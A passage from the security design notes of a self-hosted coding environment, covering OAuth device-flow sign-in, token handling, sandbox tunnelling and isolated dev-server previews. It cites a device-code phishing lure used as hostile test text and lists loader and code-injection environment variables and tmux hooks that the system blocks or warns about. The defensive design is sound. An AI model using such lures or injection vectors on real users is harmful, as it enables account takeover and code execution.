  (Tailscale / your domain) has no git site. `./stack backup` and `./stack restore` do cover it: while it is on, the repositories,
  its database and `app.ini` (one volume) are copied as `gitdata.tar.gz` with the server stopped while it is copied (longer for large repositories; not
  `forgejo dump`, which depends on the version); backups made before this, or with it off, restore without it.
  The Code page's own volume (`code-state`: its Git hosts' tokens and keys, project list, imports index) is copied the same
  way as `codestate.tar.gz` (mode 600, with the page running: its records are written as a whole new file each time, except a session's
  history, which is appended to, so it can lose at most the event being written at the moment of the copy) and restored whole with the code container stopped; the archive is checked (no name outside it, no link or device, no setuid, setgid or sticky entry) and unpacked beside the
  records before anything is changed. A backup made before this restores without it and leaves the Code page's records as they are.

### Signing in to a Git host (OAuth)

**Sign in with GitHub** and **Sign in with GitLab** (README: *Remote repositories*) connect a Git host with a token the
host issues to an application registered for DevOS ADE, once you approve it on the host's own page (a gh or glab
login imported with `./stack git-host import` is an access token instead: [above](#git-remotes-and-git-hosts)). Such
a host is one of Git hosts like the others (auth `oauth`): the same file, its token handed to git the same way (fd 3,
only for the confirmed URL's host, while the operation runs), the same *Let Claude use this host* switch (off by
default).

- [x] **No secret; the device flow only.** GitHub's device flow and GitLab's Device Authorization Grant take the
  application's (client) ID alone, which is public: no client secret and no private key are anywhere in DevOS ADE —
  a program you run on your own computer could not keep one. GitHub's web flow with PKCE still needs the client
  secret, so it is not used; GitLab's device grant needs a non-confidential application. The IDs are settings
  (`GIT_GITHUB_CLIENT_ID`, `GIT_GITHUB_APP_SLUG`, `GIT_GITLAB_CLIENT_ID`; blank: DevOS ADE's own GitHub App, and
  none for gitlab.com), changed only from the computer running DevOS ADE: an app someone else registered is theirs,
  and a GitHub App you install on repositories lets its owner act on them too.
- [x] **The project's own GitHub App, *DevOS ADE* (the default on github.com).** `code/server/oauth.mjs` names it by
  its public values only: client ID `Iv23li9eDUUgicar7aTx` and its slug, written once (`GITHUB_APP_SLUG`, `devos-ade`;
  its address is github.com/apps/<slug>). Renamed with the project, it kept its client ID: sign-ins and installs made
  before v0.25.0 keep working without signing in again. A host signed in before keeps the slug it stored until GitHub
  says otherwise: at each renewal of its token and at *Test connection*, the code container asks GitHub (its
  `/user/installations`, with that host's token, over TLS) and keeps the App's slug GitHub answers — for the project's
  App on github.com, `GITHUB_APP_SLUG` when GitHub names none — and nothing the sandbox or the page says. What a sign-in
  with it can reach: *Contents: Read and write* and *Metadata: Read-only*, on the repositories you install it on
  (*Choose repositories*) and that your account can reach — nothing else of your account. Its user tokens expire
  after 8 hours and are renewed with a refresh token (the sign-in lasts 6 months), kept in the code container like
  any sign-in. The app has one private key registered on GitHub (GitHub requires one before an app can be
  installed). Its private half was deleted right after it was made, and DevOS ADE uses no key (the device flow
  needs none). GitHub shows an app's keys only to its owner, so that is the project's word. Like any GitHub App's
  owner, the project could make a new key at any time and act on the repositories the app is installed on, within
  its permissions (Contents read and write, Metadata); new permissions need each installer's approval on GitHub. The
  app has no webhook (inactive): no events from installed repositories go anywhere. If that is not acceptable,
  install it on fewer repositories, use a fine-grained token, or register an app of your own (README: *Your own app
  for sign-in*) and name it in Settings.
  gitlab.com has no DevOS ADE application: Sign in with GitLab there needs one of yours; a GitLab of your own
  always takes its own application's ID in the Git hosts dialog.
- [x] **The code container talks to the host; TLS ends there.** The code container keeps no network of its own. Its
  requests to the host — the device code, the polling, the renewals, the account (`/user`), a GitLab revocation — go
  through a TCP connection bn-coded opens on request (`net.tunnel`) through the sandbox's own way out: the egress
  proxy's CONNECT while `TERMINAL_EGRESS=internet` (public addresses only, on the ports it opens — where git goes),
  directly with `host`, nowhere with `off`. TLS runs in the code container over that connection, and strictly: the
  certificate must name the Git host and chain to the system's roots — for github.com, api.github.com and gitlab.com
  always; a CA of your own only for a server of your own, and only when you gave it for that host in Git hosts (it then
  replaces the roots for that host alone; the dialog refuses one for github.com or gitlab.com). Verification is set
  explicitly (`rejectUnauthorized`: not even `NODE_TLS_REJECT_UNAUTHORIZED=0` in the container's environment relaxes
  it, proven), TLS 1.2 or later, and a failed check is an error — never a retry without it. So the sandbox and the proxy
  only ever see ciphertext they cannot read or change (proven: a CONNECT proxy in the test never sees the refresh
  token), and a sandbox that misbehaves can at worst drop or delay the connection: the sign-in or the renewal fails —
  availability, never secrecy. One such case ends a sign-in: a renewal that reaches the host, which voids the old
  pair as it answers, while the answer is dropped on its way back (by the sandbox, or a flaky network) — the next
  renewal is then refused (`invalid_grant`) and the host asks you to sign in again. It cannot stand in for the host
  without a certificate the code container trusts for that name. Only the Git host's own name is asked for (and
  `api.github.com` for github.com); no redirect is followed; an answer is at most 64 KiB; a tunnel is at most 2 MiB each
  way and 2 minutes, four at once. This is the one thing bn-coded connects for itself, and no new way out for the
  sandbox, which reaches the same addresses on its own.
- [x] **The code you enter, and where.** The dialog shows the user code, a countdown, and the host's page to enter it
  on as a link that you open — the page never opens it, and the browser never talks to the host about it. The code
  container checks first that the page the host named is `https://` on the Git host itself (its name and port): an
  answer naming another site is refused before anything is shown. The device code never leaves the code container.
  Starting a sign-in and following it work only from the computer running DevOS ADE (like adding a token);
  cancelling works anywhere. The polling keeps the host's interval (5 s more after each `slow_down`), stops at the
  code's expiry, after `access_denied`, `expired_token` or any other refusal, and after five failures in a row.
- **Phishing with device codes — what remains.** A device code signs in whoever enters it: someone who gets you to
  enter *their* code ("enter ABCD-1234 at github.com/login/device") gets a token of your account for *their* app.
  DevOS ADE never sends you a code: you see one only in the Git hosts dialog, right after you pressed Sign in, and
  the dialog says so. GitHub and GitLab show the app's name before you approve: check it is the one you meant
  (DevOS ADE's, or your own). Nor can the sandbox put such a message in the dialog: a failure of the tunnel (whose
  error text the sandbox writes) or of TLS (where a server names its certificate) is told in one of a few fixed
  phrases of ours, chosen by the code it names — never its text — and a provider's error only by a known OAuth error
  name ("an error of its own" otherwise), in the dialog, a plan's error, Activity and the log alike (proven with a
  tunnel answering "enter WDJB-MJHT at https://github.com/login/device" and a certificate named like it). Nor can
  git in the sandbox: when anything on the Git panel's routes fails in the sandbox's own words — a push, pull, fetch,
  clone or Test connection, a stage, unstage, discard or commit, git's status, log or diff, a branch or a remote, Write
  message (Claude Code's words then) — the code container answers a fixed sentence of ours ("git in the sandbox
  refused") and the words apart. The page never puts them in a sentence of ours ("Push failed: GitHub asks you to
  re-confirm …"): it shows them in a box of their own, without quote marks (a quote mark inside could look like their
  end), labelled *git in the sandbox said:*, under one fixed line:
  "DevOS ADE never asks you to enter a code except in Git hosts › Sign in, right after you press it."
  The box scrolls, so however long the words are (invisible characters — also Hangul fillers, the soft hyphen and
  variation selectors other than an emoji's — are shown as ⟨U+202E⟩: up to ~2,700 characters) the line stays in
  view — in the toast, the Git panel, a diff, the Review pane, the Clone dialog, Test connection's result and Recent
  use. The same for what git
  reports in an answer rather than a failure — why a folder is not a repository, a log it could not read: anything but
  bn-coded's own fixed texts is "git could not answer" (or "git could not read the log") with the words apart, in the
  same box. bn-coded's own fixed texts read plainly, as before: its reasons ("not a git repository", "git did not
  answer in time", …) and its refusals ("a branch of that name exists already", "changed on disk since it was shown",
  …), word for word from the lists in `code/server/gitreasons.mjs` — a test checks they equal what bn-coded writes (its
  `GIT_REASONS`, and the literal refusals of its git ops), and that bn-coded writes no reason another way. Proven with a
  sandbox answering such a message, on the backend (the routes, the events) and in the page (a fetch, a stage, a
  commit, a long one, no repository). Every other route keeps the sandbox's words apart the same way (`said.mjs`):
  opening, saving, renaming or uploading a file, the explorer, the terminal window, Run, the launch configurations,
  the ports, the permission rules, plugins, MCP and projects (a new project, its trust, Remove) answer "the sandbox
  refused" with the words apart (*the sandbox said:*); a CLI listing that fails ("claude plugin list failed") and a
  session that cannot start ("could not start Claude Code") keep Claude Code's own words apart (*Claude Code in the
  sandbox said:*); a failed WebSocket message is said as what did not happen ("the model was not changed", "the MCP
  server was not reconnected") with Claude Code's words apart, and a fault of the code container's own is ours,
  never labelled as theirs. The same for free text in an answer that went well: a launch configuration's or a task's
  reason, Run's results, the permission rules' files, a search, a project's settings not shown whole, a new
  project's git init — bn-coded's own fixed texts as they are, anything else (a parser quoting the file, a program's
  words) "the sandbox gave a reason of its own" with the words apart; a plugin, marketplace or MCP action ("Done." /
  "It did not work.", the CLI's message apart); an MCP server's error (any server, one a prompt-injected Claude added
  too); Claude Code's stream (the SDK's error names as they are, anything else apart; a process that ended with an
  error: its words in the conversation, the session's state text ours); a file restore, a watchlist file not put back
  and Review's Undo. A permission prompt's or a blocked action's reason is labelled as Claude Code's (or its
  classifier's) words, apart; a turn's end names only the SDK's own result subtypes ("Ended with an error" otherwise);
  a terminal window (Start, a project's terminal) is named only when its name is the one bn-coded makes, and Activity
  names the command gh says it runs, or the path git asks a login for, only in the shapes bn-gh and git use. The page
  says what failed and shows the words in the box under the same line — never "Save failed: …" with their text.
  bn-coded's own fixed texts read plainly: the lists in `gitreasons.mjs` (its reasons, its refusals, its answers'
  errors) and the SDK's error names are checked equal to what bn-coded and the SDK write. Every text on those lists is
  plain ASCII: a refusal reaches the code container through a filter that turns anything else into "?", so a "…" would
  never match (a test checks each still matches through it). Proven with the same hostile text on the files, the
  terminal window, Run, the ports, the launch configurations, a session's start, the WebSocket and the answers above.
  Still the sandbox's text as it is, where it is plainly data and labelled so: a file's content, a tool's output, a
  commit's subject, a branch's name, Claude's own answers.
- [x] **Stored like a token.** The access token, the refresh token (when the host gives one), their expiry times, the
  account, the scopes or the GitHub App's installations, and the client ID are kept in Git hosts' file (mode 600,
  unencrypted: the same caveats as a token). The page sees the account, the scopes, the expiry and whether it renews
  itself — never a token, in no answer, event or log line. A GitHub App's user token reaches only the repositories the
  app is installed on, with its permissions — its token lasts 8 hours, renewed with a refresh token for 6 months,
  without a client secret: GitHub's *Refreshing user access tokens*
  (docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/refreshing-user-access-tokens) lists
  `client_secret` as "Required unless the user access token was generated using the device flow" (an app with
  expiring tokens turned off gives a token that does not expire and no refresh token: used as it is, proven); a
  GitLab sign-in asks for
  `read_repository`, `write_repository` and `read_user` (the account's name), and reaches every project of the account.
- [x] **Renewed before it is used, once.** Before an operation (and before Claude's git gets it, while that is on), a
  token that expires within 5 minutes is renewed with the refresh token, one renewal per host at a time (operations at
  the same moment wait for it), and the new pair is written — a temporary file renamed over the old one — before git
  gets the new token; a question git asks later in an operation is answered with the token the file holds then.
  GitHub and GitLab void the old access token with the refresh token, so an operation that still holds the old one at
  that moment may fail (start it again). A renewal the host refuses (`invalid_grant`, `bad_refresh_token`: revoked,
  used up, expired) marks the host **Sign in again**: its tokens are dropped, the operation fails with that message,
  and nothing is tried again until you sign in again. A renewal's result — the new pair, or the end — is applied only
  while the host still holds the refresh token that renewal sent (compare-and-swap: a Sign in again meanwhile, or
  another renewal, is never overwritten or ended by an older one); its expiry is checked again just before (no second
  rotation), and the new pair's save is tried four times before the host asks you to sign in again (the old pair is
  void by then). A renewal that cannot reach the host is tried again by the next operation (the token is used while it
  has more than 15 s left). A host that gives no refresh token (GitLab's device grant may not) asks you to sign in
  again once its token expired.
- [x] **Removing.** **Remove** forgets the sign-in here. A GitLab sign-in is revoked on GitLab too (RFC 7009: a
  non-confidential application's own token, no secret), and so is the session a **Sign in again** replaces (best
  effort). GitHub revokes a user token only for the app's client
  secret, which DevOS ADE never has: the page says where to do it (*Settings › Applications › Authorized GitHub
  Apps*).
- **Proof** (`code/test/oauth.test.mjs`, against a stand-in provider over real TLS with a CA of the test's own,
  `code/test/oauth-mock.mjs`): the device flow (pending, `slow_down`'s 5 s more, approved; declined; expired at the
  provider and here; a verification page elsewhere refused; an unknown application), one renewal for two operations at
  once, written before git's question was answered, the old token void at the provider; a refused renewal → Sign in
  again, never a second try; a renewal that cannot reach the host; a question for another host, port or protocol gets
  nothing; GitLab's sign-in revoked on Remove; the routes only locally; no token in any answer, event or log line;
  strict TLS (another name, the system's roots for a private CA's certificate, `NODE_TLS_REJECT_UNAUTHORIZED=0`: all
  refused; a CA of yours for github.com or gitlab.com refused); a hostile tunnel's and certificate's words never shown;
  a non-expiring GitHub App token; compare-and-swap renewals and their save tried again; `net.tunnel` directly and
  through a CONNECT proxy.
  e2e `browser/code-ui-git-oauth` (`--git-server`): Sign in with GitLab against the suite's git server's provider, a
  clone and a push each renewing first, Sign in again after its refresh token was revoked there.

### Previews of dev servers in the sandbox

The Code page shows a web server running in the sandbox — `npm run dev`, Vite, Next, `python -m http.server`,
started by Claude, a background task or you in the terminal — in a pane beside the chat or in a new tab (README:
"Previews of dev servers"). What it shows is **sandbox content: treat a preview like a website from a stranger.** Its script runs in
your browser. The design keeps that script away from DevOS ADE's cookies and pages, adds no new way into the
sandbox, and opens nothing on any network.

```
browser ─ http://p5173-<capability>.<PREVIEW_DOMAIN>:<PORTAL_PORT>/   (another site than the web app's)
        ─ remote: https://<REMOTE_PREVIEW_HOST>/ + its __Host-bn_preview cookie (the same site as the web app's)
   └─ main Caddy: the local listener (caddy/preview-on.caddy), or the remote one (remote_preview, remote-*.caddy)
        forward_auth → web app /auth/verify?app=preview: the capability (remote: the cookie and your Tailscale login),
                       no Origin but the preview's own → the port
        towards the sandbox: Host and Origin = localhost:5173, no DevOS ADE cookie, no Referer, no Tailscale identity,
                             the preview's secret header
        back: + CSP frame-ancestors (the Code page, the web app) and frame-src, Set-Cookie without Domain= (and none
              with DevOS ADE's names), Referrer-Policy same-origin
   └─ terminal gateway :7682 (terminal-link only): requires and removes X-Bn-Preview-0<PREVIEW_PROXY_SECRET>
   └─ bn-preview on a UNIX socket in the sandbox (preview-socket volume) → 127.0.0.1:5173 (or [::1]:5173)
```

- [x] **Another site, so no cookie of DevOS ADE reaches a preview.** Browsers count a `.localhost` name's last two
  labels as its site (`localhost` is not on the public suffix list): a page on `preview.devos-ade.localhost` would
  be *same-site* with the web app — it would receive the web app's session cookie (`Domain=PORTAL_HOST`) and the code
  host's `SameSite=Strict` unlock cookie on its requests to them, and could plant `Domain=devos-ade.localhost`
  cookies (verified in Chromium 140). So previews live on a site of their own, `PREVIEW_DOMAIN`, which `lib/code.sh`
  derives from `PORTAL_HOST` (`devos-ade.localhost` → `devos-ade-preview.localhost`). Names on a
  `*-preview.localhost` site are the previews' alone: `./stack` refuses a `PORTAL_HOST` or an app host (`CHAT_HOST`,
  `CODE_HOST` …) there, a project named `<x>-preview` gets `<x>-preview-portal.localhost` (a second install named
  `devos-ade-preview` would otherwise be the first one's previews' site and get their requests with its cookies),
  and the web app turns previews off unless `PREVIEW_DOMAIN` is `<name>-preview.localhost` and none of its own hosts is
  on such a site. From a preview, requests to the web app, Chat, Admin, Files, the terminal and the Code page are
  *cross-site*: no cookie goes with them, and `Domain=` cookies for those hosts are refused. The e2e suite checks
  exactly this from inside a preview (`Sec-Fetch-Site: cross-site`, no `Cookie`, tossed cookies refused), against a
  control request of the Code page itself that does carry its cookie.
- [x] **A capability in the host name instead of a cookie.** A preview's host is `p<port>-<capability>`: the
  Code page's unlock time and an HMAC-SHA256 (120 bits) over the port, that time and the password fingerprint, with a
  key of its own derived from `PORTAL_SECRET`. The web app mints it on the code host (`/.bn/preview`, after the code
  host's check, only for a request from the Code page itself: `Sec-Fetch-Site: same-origin`) and checks it on every
  request to the preview site. A link names **one port**, lives exactly as long as the unlock it came from (12 hours),
  and ends with **Sign out** or a **new password** (or `PORTAL_SECRET`); a missing, forged, expired or other-port
  capability gets 403 (tested from outside, also with capabilities the test makes with the throwaway's secrets). With
  no cookie at all, the frame also works where third-party cookies are blocked. A request whose `Origin` is not the
  preview's own (another site, the Code page, another preview) is refused too; `Origin: null` only when
  `Sec-Fetch-Site: same-origin` says it came from the preview itself (an app's own `no-referrer` makes browsers send
  `null` for its form posts; no page can set `Sec-Fetch-Site`). Anyone who has a link (it is in your browser's history,
  and *Copy address* copies it) can open that port's preview from this computer until it ends.
- [x] **The dev server sees its own address.** After the check, Caddy sends `Host` and `Origin` as
  `localhost:<port>`, so Vite's, Next's and webpack's host and origin checks pass unchanged (their hot-reload
  WebSockets too), and nothing of the preview's public address: bn-preview drops `X-Forwarded-*`, `Forwarded` and
  `Via`, and Caddy drops `Referer`. A `Location` back to the same server (`http://localhost:5173/x`) becomes `/x`.
  Links the app writes into its pages are not rewritten: "Open in a new tab" is the way out. A request body of
  unknown length goes on to the dev server chunked (never unframed, where a `GET`'s body would read as a request of its
  own), and the port comes from exactly one header the main Caddy set (digits only).
- [x] **What a preview may do in the page.** The frame is `sandbox="allow-scripts allow-same-origin allow-forms
  allow-popups allow-popups-to-escape-sandbox allow-modals allow-downloads"` with no `allow-top-navigation` (it
  cannot take the Code page away — tested), `allow=""` (no camera, microphone or location delegated) and
  `referrerpolicy="no-referrer"`. `allow-same-origin` is safe because the origin is foreign: the preview keeps its own
  storage and cookies on its own site. The Code page reads nothing from the frame and listens to no message from it.
  Caddy adds a CSP of its own to every preview answer (beside the app's, both apply): `frame-ancestors` the Code page
  and the web app only, and `frame-src 'self' https: data: blob: http://*.<PREVIEW_DOMAIN>:*` — a preview cannot frame
  DevOS ADE's hosts or anything on this computer's `localhost`. It drops `X-Frame-Options`, `Clear-Site-Data`,
  `Service-Worker-Allowed` and reporting headers (bn-preview drops the app's own `frame-ancestors`, e.g. helmet's
  `'self'`, which would keep it out of the pane), makes every `Set-Cookie` host-only (`Domain=` in any spelling goes)
  and sends `Referrer-Policy: same-origin`: no Referer to other origins (it would name the capability), while the
  app's own requests keep theirs — and with it the real `Origin` of its form posts (with `no-referrer` browsers send
  `Origin: null` for those). All previews share one site, so a preview's *script* can still set a cookie for the
  preview domain that the others receive: they all come from the same sandbox, so sites of their own per preview are
  not needed for now. The Code page's own CSP gains one `frame-src` source, `http://*.<PREVIEW_DOMAIN>:<PORTAL_PORT>`
  (the web app's port only: those names resolve to this computer's loopback — see "The artifact viewer").
- [x] **No new way into the sandbox.** The gateway's preview listener (`:7682`, on `terminal-link` only) passes
  nothing to bn-preview without `X-Bn-Preview-0<PREVIEW_PROXY_SECRET>` (128 random bits, new at every
  `./stack code enable`, in the two Caddys' environments only — never in the sandbox, the code container or the
  web app) and removes it on the way; without a real secret it answers 503. The sandbox cannot reach `:7682` (tested).
  bn-preview (`terminal/bin/bn-preview.mjs`, Node built-ins) listens only on its UNIX socket (mode 700) and connects
  only to the sandbox's own `127.0.0.1` / `::1`: the servers started in there. It caps connections (256) and ends
  idle ones; bn-terminal restarts it like bn-coded. Like everything in the sandbox, it is not a boundary for the
  sandbox (anything there can replace it): it only carries the sandbox's own content.
- [x] **Ports and launch.json.** The Ports panel lists what listens on the sandbox's loopback or all addresses
  (`ports.list`: `/proc/net/tcp{,6}` and each socket's process, read by bn-coded in the sandbox; every row checked
  again by the code container and the page). **Stop** sends SIGTERM only to the process that listens on that port at
  that moment (never PID 1, never bn-coded). The workspace's `.claude/launch.json` (the Claude Code desktop app's
  dev-server list) is read and checked by bn-coded; **Start** runs an entry's command — the file's, never the page's —
  in a new window of the terminal's tmux session, with `PORT` set. The file is the workspace's, which anything in the
  sandbox can write — Claude in *Accept edits* too — so Start shows the entry in full first: the program and every
  argument, the folder, and every environment variable **with its value**, with a warning on the ones that run or
  load code before the command (`BASH_ENV`, `ENV`, `NODE_OPTIONS`, `NODE_PATH`, `LD_*`, `PATH`, `HOME`,
  `PYTHONSTARTUP`, `PYTHONPATH`, `PERL5OPT`, `PERL5LIB`, `RUBYOPT`, `RUBYLIB`, `JAVA_TOOL_OPTIONS`, `_JAVA_OPTIONS`,
  `JDK_JAVA_OPTIONS`, `npm_config_*` in any case, `GIT_*`, `BROWSER`: warned, not refused). The page sends the
  entry's name and a SHA-256 of exactly what it showed (arguments, folder, environment, port), computed by the code
  container; bn-coded reads the file again and refuses an entry that no longer matches ("changed since it was shown:
  review it again"), so a file swapped between seeing it and clicking does not run. The confirmation comes again whenever the entry
  changes (the page remembers the digests you started, in this browser). It binds the program file too: the first
  argument as Start's environment finds it (the image's own folders first in `PATH`), shown with whether it is the
  image's own (root's alone) or one anything in the sandbox could change (`~/.local/bin`, the workspace) — and such a
  program's contents, by their SHA-256, when it is at most 1 MiB (a larger one: its path only, said). Settings outside
  the files are kept out as far as bn-coded can: the window's bash starts without `BASH_ENV`, `ENV`, `SHELLOPTS`,
  `BASHOPTS` and `PS4`, with `LD_PRELOAD`, `LD_AUDIT`, `LD_LIBRARY_PATH`, `GCONV_PATH` and `GLIBC_TUNABLES` set empty
  for the window (tmux's global environment, which every new window gets and anything in the sandbox can set), and
  runs `env -i` with an environment made by bn-coded — `HOME`, `USER`, `LANG`, `LC_*`, `TZ`, `TMPDIR` of the
  container's own environment, its `PATH` with the image's root-owned folders first, `TERM`, and npm told to read
  neither the user's `~/.npmrc` nor the global npmrc (`~/.local/etc/npmrc` under the image's `NPM_CONFIG_PREFIX`) —
  plus the entry's own variables (shown) and `PORT`. bn-coded calls the image's `tmux` by its path, never one first in
  `PATH`. The confirmation still binds what is shown, not what the program then reads: `npm run dev` runs whatever the
  workspace's `package.json` says when it starts, and its scripts' programs are the workspace's.
- [x] **What the confirmations protect against, and what not.** *Start* and *Run* protect against **changed files**:
  the workspace's (launch.json, package.json, the Makefile, pyproject.toml, a `.npmrc`) and the user and global npmrc,
  which Claude or any command can change between your look and your click. They do not protect against **code already
  running in the sandbox**: it also controls the terminal's tmux server (its hooks, its environment, even the server
  itself), which makes the window. bn-coded narrows that: right before each window it asks tmux for its hooks (global,
  global window and pane, the session's) and its global and session environment, and reads the server's own
  environment, and refuses the window — "run it in the terminal yourself, or remove them, or restart the terminal" —
  when a hook (`after-new-window`, …, which could replace the window's command or type into it) or a loader variable
  (`LD_*`, `GCONV_PATH`, `GLIBC_TUNABLES`, `BASH_FUNC_*`, which act in `/usr/bin/env` and bash before `env -i`) is set
  there. A process that replaces the tmux server or bn-coded itself is beyond that: the sandbox is not a boundary
  against itself (see the start of this section).
- [x] **Run & test.** bn-coded lists the workspace's tasks from its top folder's files, read as text — regular files of
  at most 1 MiB, never through a link or from a FIFO, and `make` (GNU make, the image's own) is never asked to list them
  (a Makefile's `$(shell …)` would run):
  `package.json`'s scripts, a Makefile's `name:` lines, `pyproject.toml`'s `[project.scripts]` and
  `[tool.poetry.scripts]` lines, each read in linear time (tested on crafted files). A task runs only through a fixed
  wrapper with its name as one argument after `--`, with the image's own programs by their absolute path (root's alone,
  through their links; a task is not offered without them) — `<node> <npm-cli.js> run -- <name>` (npm through the
  image's node: npm's own `#!/usr/bin/env node` would look `node` up in `PATH`), `<make> -- <target>`, or `<python3> -I
  -c <a fixed loader> <name> <module:function>` (isolated: no `PYTHON*` variables or user site-packages, and the
  workspace first on `sys.path` only after the loader's own imports, for the entry point's module — the workspace's
  code) — never a command line built from the files or sent by the page, and only with a name of a fixed set of
  characters (letters, digits and `_ . : @ / + -` for npm; others are listed with the reason, not offered), in a new
  window of the terminal's tmux (each argument its own) in the same environment as launch.json's Start above (bash
  without `BASH_ENV` & co., then `env -i` with bn-coded's own few variables, the image's folders first in `PATH`, no
  user or global npmrc). The files are the workspace's, which anything in the sandbox can write — Claude in *Accept
  edits* too — so **Run** shows the task in full first: each argument, the script with the `pre…`/`post…` scripts npm
  runs around it by itself, the recipe or the entry point, and a workspace `.npmrc` in full (the values of its
  secrets — auth, tokens, passwords, keys — not shown; the file is bound by its SHA-256), which npm reads first
  (`script-shell`, `node-options` … change what runs; a URL's user and password are not shown either). The page sends
  the task's source and name and a SHA-256 of what
  it showed — the wrapper, those texts, and the files read besides by their own SHA-256 (`.npmrc`; the whole Makefile,
  whose variables decide its recipes) — computed by the code container over what it passed on (only the fixed
  wrappers' shapes pass); bn-coded lists the files again and refuses a task that no longer matches ("changed since it
  was shown", 409). The confirmation comes again whenever the task changes (the page remembers the digests you ran,
  in this browser). The check holds when you click Run, not while the program runs (it reads `package.json` itself a
  moment later), and it binds the command and the texts shown, not what they then run: the programs a script names
  are the workspace's (`node_modules/.bin` comes first on npm's `PATH`, then the image's folders, then
  `~/.local/bin`) and a Makefile may include other files — both the sandbox's to change, and the confirmation says
  so. A `.npmrc` that is a link (or larger than 1 MiB) refuses npm's
  tasks. The runner (bn-coded's `--run-task`, in that window) gives the task no input (`/dev/null`: a test runner runs
  once instead of watching), shows its output there and keeps its exit status and last 64 KiB in `/tmp/bn-coded/runs`
  (the last 20 runs; at most 8 at once); anything in the sandbox can write those files, so the code container and the
  page check what comes back and show it as text. A Problems row makes the run's window the terminal's current one
  (`tmux select-window` on an id checked to be `@<number>`). **Ask Claude** only drafts a prompt, never sent by itself;
  what Claude then runs goes through the session's permission mode and its cards like any other command. Everything
  runs in the sandbox, never on your computer: a `package.json` whose scripts changed is still flagged by the
  watchlist (your own `npm` would run them there).
- [x] **Over remote access: off unless turned on; then one host, a cookie naming the port.** `REMOTE_PREVIEW=true`
  (blank is off: the preview host would be the same site as every other app of your tailnet or domain — except with a
  `REMOTE_PREVIEW_DOMAIN` of its own, where blank is on), and wherever the Code page is remote, its previews have one
  host of their own, `REMOTE_PREVIEW_HOST` —
  `<base>-preview.<tailnet>.ts.net` (one more Tailscale Service) or `preview.<your domain>`. A Tailscale Service is a
  single name (no wildcards; every name is in public CT logs), and a capability in the host name would also reach DNS
  resolvers and the TLS handshake's server name, so the port is in a cookie instead: `__Host-bn_preview` (host-only,
  `Secure`, `HttpOnly`, `SameSite=Strict`, `Path=/`), signed with a key of its own, holding the port, the Code page
  unlock's time and the Tailscale login. It is set by a **hand-off**: `/.bn/preview` on the code host (the page itself
  only, `Sec-Fetch-Site: same-origin`; session and unlock checked) mints a token — its own salt, 60 seconds, one use
  (its nonce is remembered until it expires), for that preview host only, with the unlock's time, the port and the
  login, the password fingerprint, refused if minted before the web app last started — and the browser takes it to the
  preview host's `/.bn/preview-callback`, which Caddy hands to the web app before the host's check. The web app sets the
  cookie for the rest of the unlock's 12 hours and sends the browser on to a path on the same host (`Cache-Control:
  no-store`, `Referrer-Policy: no-referrer`). Every request to the preview host then needs that cookie (valid for the
  login Tailscale names, the unlock not ended by **Sign out**, the password unchanged) and the preview's own `Origin`,
  like the local capability. `SameSite=Strict` holds in the Code page's pane: the web app, the Code page and the preview
  are one site there (checked in Chromium by `tests/e2e/remote/run.sh`). The preview's script cannot read the cookie
  (`HttpOnly`) or replace it (a script cannot overwrite an `HttpOnly` cookie, and the dev server's own `Set-Cookie` with
  DevOS ADE's names is dropped by Caddy); Caddy strips it, with every other `bn_*` cookie and your Tailscale identity
  headers, before the sandbox. One host serves every port, so a browser previews **one port at a time** there — and for
  the same reason it takes no service worker: the host refuses `Service-Worker: script` requests (a worker would outlive
  the port, the unlock and Sign out on that origin, and would see the hand-off's links). This computer's previews keep
  their workers: an origin per port and unlock.
- [x] **Same-site over remote access, so the apps refuse it.** Unlike here, the remote preview host is on the same site
  as the web app and the apps, whose `SameSite=Strict` cookies therefore go with its requests: every app host refuses a
  preview's `Origin` and any other host's script requests ([the same-site guard](#the-same-site-guard)). In own-domain
  mode `REMOTE_PREVIEW_DOMAIN` puts the previews on a registrable domain of their own instead — another site again, as
  here: no cookie of DevOS ADE goes with their requests, and their script cannot set cookies for your domain. Their
  cookie is then a third-party one in the pane (`SameSite=None; Partitioned`: kept for the Code page's site only;
  browsers that block third-party cookies need **Open in a new tab**).

Remaining risks:
- **Over remote access a preview shares the web app's site** — and that of every other app of your tailnet or domain
  (Tailscale; own domain without `REMOTE_PREVIEW_DOMAIN`), which is why it is off unless `REMOTE_PREVIEW=true`. Its
  script can open DevOS ADE's pages (as any link can), send your other apps there requests with their cookies, set
  cookies for the whole site (never the `__Host-` session cookies; Open WebUI's `token` could be shadowed, but not
  forged), and fill it with cookies until requests to every host of the site fail (clear the site's cookies:
  [docs/remote.md](remote.md#previews-of-dev-servers-over-remote-access)). The guard keeps it from reading or changing
  anything in DevOS ADE.
- **Script in a preview has your browser's network.** With `TERMINAL_EGRESS=off` the sandbox has no internet, but a
  preview's script runs in your browser, which has: it can send out what the dev server serves it (your workspace's
  files, if the app serves them). And a page from `localhost` may call services on your computer's `localhost` as
  any local page can (browsers' private-network rules do not stand between two local addresses). Open previews of
  what you or Claude started, as you would open a local web app.
- **A link is a key for 12 hours.** It works for that port from any browser on this computer until the unlock ends,
  Sign out or a new password; it is in the browser's history. A tab left open, or a service worker the app installed
  (allowed: PWA development needs them), can keep serving and running the app's script on that origin after Sign
  out; anything new from the sandbox needs a new link, as the origin changes with each unlock.
- **A link can reach DNS.** Browsers answer `*.localhost` names themselves, but Safari on macOS 15, `curl`, `wget`
  and Python ask the system's resolver, which may pass the name — the capability with it — to your DNS server. Paste
  a link (*Copy address*) only into a browser that resolves `.localhost` itself (Chrome, Firefox, Safari on macOS 26).
- **Every request asks the web app** (as for every app host): the e2e suite measures it on each run (a few ms per
  request; its result line says how much).
- **The app's cookies in the pane.** In the pane a preview is a frame from another site. Even where third-party
  cookies are allowed (default Chrome), its requests are cross-site there, so cookies the app sets without
  `SameSite=None` (browsers treat a cookie without `SameSite` as `Lax`) are not sent back to it; where third-party
  cookies are blocked (Safari, Chrome with that setting, the e2e suite's Chromium) none are kept at all. An app's
  sign-in therefore works in a new tab, where the preview is first-party. (DevOS ADE's own check needs no cookie.)
  Relaxing the app's cookies instead (`SameSite=None; Partitioned`) would hand them to every site in a new tab, so
  they are left as the app sets them.
- **Browsers.** Safari resolves `*.localhost` names only where macOS does (macOS 26; not 15), like the stack's
  other hosts. Apps that need cross-origin isolation (`SharedArrayBuffer`) work in a new tab, not in the frame. An app
  whose page calls another port (`fetch('http://localhost:3000')`) reaches your computer's localhost, not the
  sandbox's: use the dev server's proxy (Vite's `server.proxy`) or a relative URL.

### The artifact viewer

Some previews must run what a file holds or parse it as HTML: an **HTML file** (a generated report or a small app is
